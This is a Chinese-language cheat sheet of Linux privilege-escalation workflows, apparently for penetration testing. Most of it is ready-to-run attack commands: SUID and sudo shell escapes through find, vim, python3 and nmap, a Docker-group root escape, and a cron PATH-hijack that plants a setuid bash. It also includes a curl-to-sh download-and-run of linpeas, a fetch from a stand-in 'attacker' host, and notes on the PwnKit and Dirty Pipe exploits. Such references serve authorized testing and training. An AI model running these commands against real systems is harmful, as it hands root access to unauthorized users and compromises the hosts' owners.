# Linux 权限提升（Privilege Escalation）工作流程

## 工作流程 1：手动枚举（Manual Enumeration）

### 系统信息
```bash
# 操作系统和内核版本
uname -a
cat /etc/os-release
cat /proc/version

# 检查可写路径
find / -writable -type d 2>/dev/null
find / -writable -type f 2>/dev/null

# 网络信息
ip a
ss -tlnp
netstat -tulpn
```

### SUID/SGID 二进制文件
```bash
# 查找 SUID 二进制文件
find / -perm -4000 -type f 2>/dev/null
find / -perm -2000 -type f 2>/dev/null

# 与 GTFOBins 交叉比对
# https://gtfobins.github.io/
```

### Sudo 配置
```bash
sudo -l
# 检查以下内容：
# - (ALL) NOPASSWD: /usr/bin/vim
# - (ALL) NOPASSWD: /usr/bin/find
# - (ALL) NOPASSWD: /usr/bin/python3
# - 通配符条目: /usr/bin/rsync *
```

### Cron 任务
```bash
cat /etc/crontab
ls -la /etc/cron.*
crontab -l
# 监控进程以发现隐藏的 cron 任务
# 使用 pspy 查看以 root 身份运行的进程
```

### 能力（Capabilities）
```bash
getcap -r / 2>/dev/null
# 值得关注的能力：
# cap_setuid - python3、perl、ruby
# cap_dac_override - 任意二进制文件
# cap_net_raw - tcpdump
```

## 工作流程 2：自动化枚举

### LinPEAS
```bash
# 下载并运行
curl -L https://github.com/peass-ng/PEASS-ng/releases/latest/download/linpeas.sh | sh

# 或传输后运行
wget http://attacker/linpeas.sh
chmod +x linpeas.sh
./linpeas.sh -a 2>&1 | tee linpeas_output.txt
```

### Linux Exploit Suggester
```bash
wget https://raw.githubusercontent.com/mzet-/linux-exploit-suggester/master/linux-exploit-suggester.sh
chmod +x linux-exploit-suggester.sh
./linux-exploit-suggester.sh
```

## 工作流程 3：常见利用方式

### SUID 二进制利用（GTFOBins）
```bash
# /usr/bin/find 带 SUID
find . -exec /bin/sh -p \; -quit

# /usr/bin/python3 带 SUID
python3 -c 'import os; os.execl("/bin/sh", "sh", "-p")'

# /usr/bin/vim 带 SUID
vim -c ':!sh'

# /usr/bin/nmap 带 SUID（旧版本）
nmap --interactive
!sh
```

### Sudo 滥用示例
```bash
# sudo vim
sudo vim -c ':!sh'

# sudo find
sudo find / -exec /bin/sh \; -quit

# sudo python3
sudo python3 -c 'import pty; pty.spawn("/bin/bash")'

# sudo env 配合 LD_PRELOAD
# 如果设置了 env_keep+=LD_PRELOAD：
# 编译生成 shell 的共享对象
# sudo LD_PRELOAD=/tmp/exploit.so /usr/bin/any_allowed_command
```

### PwnKit（CVE-2021-4034）
```bash
# 检查是否存在漏洞
pkexec --version
# 存在漏洞：polkit < 0.120

# 多个公开漏洞利用可用
# 用法：编译并运行 - 立即获得 root
```

### Dirty Pipe（CVE-2022-0847）
```bash
# 检查内核版本
uname -r
# 存在漏洞：5.8 <= 内核 < 5.16.11、5.15.25、5.10.102

# 漏洞通过管道拼接（pipe splice）覆盖只读文件
```

## 工作流程 4：高级技术

### Docker 逃逸（用户在 docker 组时）
```bash
# 检查组成员身份
id
# 如果在 docker 组中：
docker run -v /:/mnt --rm -it alpine chroot /mnt sh
```

### NFS Root Squashing 绕过
```bash
# 检查 NFS 导出
showmount -e target
cat /etc/exports
# 如果设置了 no_root_squash：
# 挂载共享、创建 SUID 二进制文件、在目标上执行
```

### Cron 中的 PATH 劫持
```bash
# 如果 cron 任务使用相对路径：
# 在可写的 PATH 目录中创建恶意二进制文件
echo '#!/bin/bash\ncp /bin/bash /tmp/rootbash && chmod +s /tmp/rootbash' > /tmp/command_name
chmod +x /tmp/command_name
# 等待 cron 执行，然后：
/tmp/rootbash -p
```
